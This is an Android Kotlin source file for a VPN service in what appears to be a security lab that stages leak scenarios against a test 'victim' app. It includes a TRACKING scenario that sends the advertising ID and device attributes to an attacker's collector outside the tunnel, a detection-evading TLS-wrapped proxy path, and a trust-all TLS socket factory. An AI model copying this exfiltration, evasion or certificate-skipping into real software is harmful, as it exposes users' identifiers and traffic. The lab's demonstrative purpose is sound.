package dev.lab.vpn

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Intent
import android.net.VpnService
import android.os.Handler
import android.os.Looper
import android.os.ParcelFileDescriptor
import android.util.Log
import java.io.IOException
import java.net.DatagramSocket
import java.net.InetSocketAddress
import java.net.Socket
import java.util.concurrent.ExecutorService
import java.util.concurrent.Executors
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicLong

/**
 * The lab VPN gateway. Establishes a TUN open to exactly one app
 * (dev.lab.victim) and hands the TUN fd to a [Tunnel] (tun2socks) so its
 * traffic flows through the selected SOCKS5 proxy. Runs as a foreground
 * service with a persistent notification while the tunnel is up.
 *
 * Start with action [ACTION_START] and the tunnel-config extras; stop with
 * [ACTION_STOP]. Later tasks add the local SOCKS proxy (whose sockets must be
 * protected via VpnService.protect) and scenario-specific routing behavior.
 */
class LabVpnService : VpnService() {

    companion object {
        const val VICTIM_PACKAGE = "dev.lab.victim"

        const val ACTION_START = "dev.lab.vpn.START"
        const val ACTION_STOP = "dev.lab.vpn.STOP"

        const val EXTRA_SCENARIO = "dev.lab.vpn.extra.SCENARIO"
        const val EXTRA_PROXY_HOST = "dev.lab.vpn.extra.PROXY_HOST"
        const val EXTRA_PROXY_PORT = "dev.lab.vpn.extra.PROXY_PORT"
        const val EXTRA_ROUTE_ALL = "dev.lab.vpn.extra.ROUTE_ALL"
        const val EXTRA_DNS_SERVER = "dev.lab.vpn.extra.DNS_SERVER"
        const val EXTRA_BOOTSTRAP_URL = "dev.lab.vpn.extra.BOOTSTRAP_URL"
        const val EXTRA_OBFUSCATED = "dev.lab.vpn.extra.OBFUSCATED"

        private const val TAG = "LabVpnService"
        private const val TUN_ADDR = "10.255.0.2"
        private const val MTU = 1500

        // KILL_SWITCH watchdog tuning: probe every 2 s, 1.5 s per probe, trip
        // after 3 consecutive failures — ~6 s detection on the lab LAN (the
        // dead proxy answers TCP RST), ~10.5 s worst case (every probe burns
        // the full connect timeout against a silently dropping proxy).
        private const val WATCHDOG_INTERVAL_MS = 2000L
        private const val WATCHDOG_PROBE_TIMEOUT_MS = 1500
        private const val WATCHDOG_FAILURES = 3

        private const val CHANNEL_ID = "vpn-lab-tunnel"
        private const val NOTIFICATION_ID = 1
    }

    private var tunnel: Tunnel? = null
    private var localProxy: LocalSocksProxy? = null

    /**
     * KILL_SWITCH proxy-death detection (see [startProxyWatchdog]): [watchdogActive]
     * is the watchdog loop's run flag, [watchdogGeneration] identifies the tunnel
     * generation a watchdog belongs to so a stale watchdog can never tear down a
     * newer tunnel.
     */
    private val watchdogActive = AtomicBoolean(false)
    private val watchdogGeneration = AtomicLong(0)

    /**
     * Serializes every tunnel lifecycle operation off the main thread.
     *
     * Engine.stop() (tun2socks, gomobile) blocks until the gVisor netstack
     * has torn down every session endpoint — seconds to minutes when
     * sessions are stuck against a dead/hung proxy (the KILL_SWITCH demo
     * state, or the phone off the lab AP). Running it on the main thread
     * froze the whole app ("Input dispatching timed out" ANRs when stopping
     * the tunnel), so both start and stop run on this single worker. One
     * thread also guarantees Engine.insert/start/stop never interleave,
     * which the Go engine does not tolerate.
     */
    private lateinit var tunnelOps: ExecutorService
    private lateinit var mainHandler: Handler

    override fun onCreate() {
        super.onCreate()
        tunnelOps = Executors.newSingleThreadExecutor { r -> Thread(r, "tunnel-lifecycle") }
        mainHandler = Handler(Looper.getMainLooper())
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        when (intent?.action) {
            ACTION_STOP -> {
                // Cheap bookkeeping first so the notification vanishes and the
                // UI is free immediately; the blocking engine teardown runs on
                // [tunnelOps] below.
                stopForeground(STOP_FOREGROUND_REMOVE)
                stopSelf()
                tunnelOps.execute { stopTunnel() }
            }
            ACTION_START -> {
                // startForeground() must happen on the main thread HERE, not
                // inside the worker: a startForegroundService() intent has a
                // ~5s deadline, and the worker may be busy unwinding a stuck
                // previous engine for minutes. The final config (OBFUSCATED's
                // local-proxy override) is resolved here too, so the
                // notification shows the path actually being brought up.
                var config = configFromIntent(intent)
                if (config.obfuscated) {
                    config = config.copy(
                        proxyHost = LocalSocksProxy.LOCAL_HOST,
                        proxyPort = LocalSocksProxy.DEFAULT_PORT,
                    )
                }
                startForeground(NOTIFICATION_ID, buildNotification(config))
                tunnelOps.execute { startTunnel(config) }
            }
            else -> Log.w(TAG, "ignoring intent without action ${intent?.action}")
        }
        return Service.START_NOT_STICKY
    }

    override fun onDestroy() {
        // Never touch the engine inline here: onDestroy runs on the main
        // thread and Engine.stop() blocks. The queued teardown is a no-op when
        // nothing is running (e.g. ACTION_STOP already handled it).
        tunnelOps.execute { stopTunnel() }
        tunnelOps.shutdown()
        super.onDestroy()
    }

    /** Parses the tunnel config from a start intent. */
    fun configFromIntent(intent: Intent): TunnelConfig {
        val scenario = intent.getStringExtra(EXTRA_SCENARIO)?.let { name ->
            Scenario.entries.firstOrNull { it.name == name }
        } ?: Scenario.BASELINE
        return TunnelConfig(
            scenario = scenario,
            proxyHost = intent.getStringExtra(EXTRA_PROXY_HOST) ?: "10.42.0.1",
            proxyPort = intent.getIntExtra(EXTRA_PROXY_PORT, 1080),
            // Scenario-aware defaults (Task 9 fix): a null-valued EXTRA_DNS_SERVER
            // (Bundle stores null) must NOT re-default to 10.42.0.2 for DNS_LEAK,
            // and a bare EXTRA_SCENARIO=DNS_LEAK must not establish 0.0.0.0/0.
            routeAll = LeakConfig.routeAllFor(
                scenario,
                if (intent.hasExtra(EXTRA_ROUTE_ALL)) intent.getBooleanExtra(EXTRA_ROUTE_ALL, false) else null,
            ),
            dnsServer = LeakConfig.dnsServerFor(scenario, intent.getStringExtra(EXTRA_DNS_SERVER)),
            bootstrapUrl = intent.getStringExtra(EXTRA_BOOTSTRAP_URL),
            obfuscated = intent.getBooleanExtra(EXTRA_OBFUSCATED, false),
        )
    }

    /**
     * Establishes the TUN and starts forwarding through the proxy.
     * Runs on [tunnelOps] — never the main thread (the engine calls here can
     * block). The OBFUSCATED local-proxy override and startForeground() were
     * already done on the main thread in [onStartCommand].
     */
    fun startTunnel(config: TunnelConfig) {
        stopTunnel()

        try {
            if (config.obfuscated) {
                // OBFUSCATED: tun2socks -> in-app proxy (127.0.0.1:1081) -> TLS ->
                // cdn.lab.test:4433. The in-app proxy's outbound sockets are
                // protected AND wrapped in TLS so the SOCKS5 stream is not visible
                // on the wire (detection-evading path).
                startLocalProxy()
            }
            val fd = establishInterface(config)
            val t = Tun2SocksAdapter()
            t.start(this, fd, config)
            tunnel = t
            // KILL_SWITCH: probe the lab proxy and remove the TUN when it dies,
            // so the victim's traffic actually exits directly (the demo's leak).
            if (ProxyWatchdog.shouldStart(config.scenario)) {
                startProxyWatchdog(config.proxyHost, config.proxyPort)
            }
            // TRACKING: after the tunnel is up, exfiltrate the AdID + device
            // attributes to the attacker's collector, OUTSIDE the tunnel.
            if (config.scenario == Scenario.TRACKING) {
                Thread {
                    Tracking.post(
                        Tracking.DEFAULT_TRACK_URL,
                        Tracking.buildReportJson(
                            Tracking.readAdvertisingId(this),
                            Tracking.collectAttrs(this),
                        ),
                    )
                }.start()
            }
        } catch (e: Exception) {
            // Keep the app alive and in the same graceful failure path whether
            // the local proxy bind or the TUN establishment fails: log, surface
            // to the user, release resources, stop the service.
            Log.e(TAG, "failed to start tunnel", e)
            mainHandler.post {
                android.widget.Toast.makeText(
                    this, "tunnel start failed: ${e.message}", android.widget.Toast.LENGTH_LONG
                ).show()
            }
            stopLocalProxy()
            stopForeground(STOP_FOREGROUND_REMOVE)
            stopSelf()
        }
    }

    // startLocalProxy()/stopLocalProxy() route tun2socks through the in-app
    // proxy (OBFUSCATED scenario) so its outbound sockets are protected AND
    // wrapped in TLS to cdn.lab.test:4433.
    /** Starts the in-app SOCKS5 proxy, wrapping its outbound dial in TLS. */
    private fun startLocalProxy() {
        stopLocalProxy()
        val protector = object : SocketProtector {
            override fun protect(socket: Socket): Boolean = this@LabVpnService.protect(socket)
            override fun protect(socket: DatagramSocket): Boolean = this@LabVpnService.protect(socket)
        }
        val proxy = LocalSocksProxy(
            LocalSocksProxy.DEFAULT_PORT,
            protector,
            dialer = TlsDialer(protector, LabTls.trustAllSocketFactory()),
        )
        // Throws on bind failure; the caller's catch turns it into the
        // graceful failure path instead of an app crash.
        proxy.start()
        localProxy = proxy
    }

    /** Stops the in-app SOCKS5 proxy, if running. */
    private fun stopLocalProxy() {
        localProxy?.stop()
        localProxy = null
    }

    /**
     * Tears down the active tunnel and any local proxy, if any. Blocking:
     * Engine.stop() waits for every netstack endpoint to unwind (seconds to
     * minutes with stuck sessions), so this must only run on [tunnelOps] —
     * never the main thread. Detaching the references first makes repeated
     * calls (ACTION_STOP followed by onDestroy) safe: the teardown happens
     * exactly once, on the thread that first observed the tunnel.
     */
    fun stopTunnel() {
        watchdogActive.set(false) // KILL_SWITCH watchdog must not trip on a manual stop
        val t = tunnel
        tunnel = null
        t?.stop()
        stopLocalProxy()
    }

    /**
     * KILL_SWITCH watchdog: probes the SOCKS5 proxy from OUTSIDE the tunnel and
     * tears the TUN down once [WATCHDOG_FAILURES] consecutive probes fail, so a
     * proxy killed mid-demo (run_proxy.sh stop) produces the promised leak
     * instead of a blackhole — Android never removes a TUN on its own while the
     * VPN app keeps running.
     *
     * Every probe socket is protect()ed BEFORE connect(): without it the probe
     * itself would enter the TUN and pile sessions onto tun2socks (the
     * stuck-teardown state). On the lab LAN a dead proxy answers with TCP RST,
     * so the three failures land within ~6 s; worst case (silent drop, every
     * probe burning the full timeout) is ~10.5 s.
     *
     * The teardown is double-guarded: only the thread whose generation matches
     * the current one may stop the tunnel, so a stale watchdog (proxy flapped
     * back up and the tunnel restarted) can neither kill the new tunnel nor
     * show its toast. Runs on its own daemon thread; never touches the engine
     * directly — the actual teardown is queued to [tunnelOps].
     */
    private fun startProxyWatchdog(host: String, port: Int) {
        val gen = watchdogGeneration.incrementAndGet()
        watchdogActive.set(true)
        val policy = WatchdogPolicy(WATCHDOG_FAILURES)
        Thread({
            var tripped = false
            while (watchdogActive.get()) {
                val probe = Socket()
                val ok = try {
                    probe.use { socket ->
                        protect(socket) // before connect: an unprotected probe loops into the TUN
                        socket.connect(InetSocketAddress(host, port), WATCHDOG_PROBE_TIMEOUT_MS)
                        true
                    }
                } catch (_: IOException) {
                    false
                }
                if (ok) {
                    policy.onSuccess()
                } else if (policy.onFailure()) {
                    tripped = true
                    break
                }
                try {
                    Thread.sleep(WATCHDOG_INTERVAL_MS)
                } catch (_: InterruptedException) {
                    break
                }
            }
            if (!tripped || !watchdogActive.compareAndSet(true, false)) return@Thread
            val gen0 = gen
            tunnelOps.execute {
                if (watchdogGeneration.get() == gen0) {
                    Log.i(TAG, "KILL_SWITCH watchdog: proxy $host:$port dead; removing TUN")
                    stopTunnel()
                }
            }
            mainHandler.post {
                if (watchdogGeneration.get() == gen0) {
                    android.widget.Toast.makeText(
                        this,
                        "KILL_SWITCH: proxy dead — TUN removed; victim traffic now exits directly (leak)",
                        android.widget.Toast.LENGTH_LONG,
                    ).show()
                    stopForeground(STOP_FOREGROUND_REMOVE)
                    stopSelf()
                }
            }
        }, "proxy-watchdog").apply {
            isDaemon = true
            start()
        }
    }

    /**
     * Builds the TUN (routing decided by [LeakConfig]): routeAll → 0.0.0.0/0;
     * DNS_LEAK → only the gateway 10.42.0.1/32 with NO pushed DNS (so DNS to
     * 10.42.0.2 goes OUTSIDE the VPN); other narrow-route scenarios → the lab
     * subnet. Pushes the lab DNS server when configured, and allows ONLY the
     * victim app.
     *
     * Loop prevention: the victim-only allowlist automatically excludes this
     * app's own UID, so the engine's SOCKS5 connections (and any other
     * vpn-lab traffic) leave via the default interface and never re-enter
     * the TUN. (addDisallowedApplication is mutually exclusive with
     * addAllowedApplication and would throw.) Java-side sockets must still
     * call VpnService.protect().
     */
    private fun establishInterface(config: TunnelConfig): ParcelFileDescriptor {
        // Make leak-scenario behavior explicit up front (Task 9).
        LeakConfig.leakNotice(config.scenario)?.let { notice ->
            Log.i(TAG, notice)
        }

        val builder = Builder()
            .setMtu(MTU)
            .addAddress(TUN_ADDR, 32)

        val ipv4Route = LeakConfig.ipv4Route(config.scenario, config.routeAll)
        val (addr, prefix) = ipv4Route.split("/").let { it[0] to it[1].toInt() }
        builder.addRoute(addr, prefix)

        config.dnsServer?.let { builder.addDnsServer(it) }

        builder.setSession("vpn-lab: ${config.scenario}")
        builder.addAllowedApplication(VICTIM_PACKAGE)

        return builder.establish()
            ?: error("VpnService.establish() returned null; user must grant VPN permission")
    }

    /** Persistent, low-importance notification required for the foreground VPN service. */
    private fun buildNotification(config: TunnelConfig): Notification {
        val nm = getSystemService(NotificationManager::class.java)
        nm.createNotificationChannel(
            NotificationChannel(CHANNEL_ID, "vpn-lab tunnel", NotificationManager.IMPORTANCE_LOW)
        )
        val leakNote = LeakConfig.leakNotice(config.scenario)
        val text = buildString {
            append("scenario ${config.scenario} -> socks5://${config.proxyHost}:${config.proxyPort}")
            leakNote?.let { append(" | ").append(it) }
        }
        return Notification.Builder(this, CHANNEL_ID)
            .setSmallIcon(android.R.drawable.ic_lock_lock)
            .setContentTitle("vpn-lab tunnel running")
            .setContentText(text)
            .setOngoing(true)
            .build()
    }
}
